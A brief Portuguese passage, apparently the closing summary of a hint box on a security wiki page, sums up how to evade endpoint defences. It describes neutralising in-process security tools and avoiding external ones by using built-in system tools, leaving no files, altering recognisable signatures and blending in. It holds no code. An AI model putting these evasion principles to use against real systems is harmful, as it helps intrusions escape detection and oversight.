O que roda no seu processo, você neutraliza. O que roda fora, você evita: usando o que é do sistema, não deixando arquivos, mudando o que é reconhecido, parecendo normal e fazendo o trabalho sensível em outro lugar.
{% endhint %}
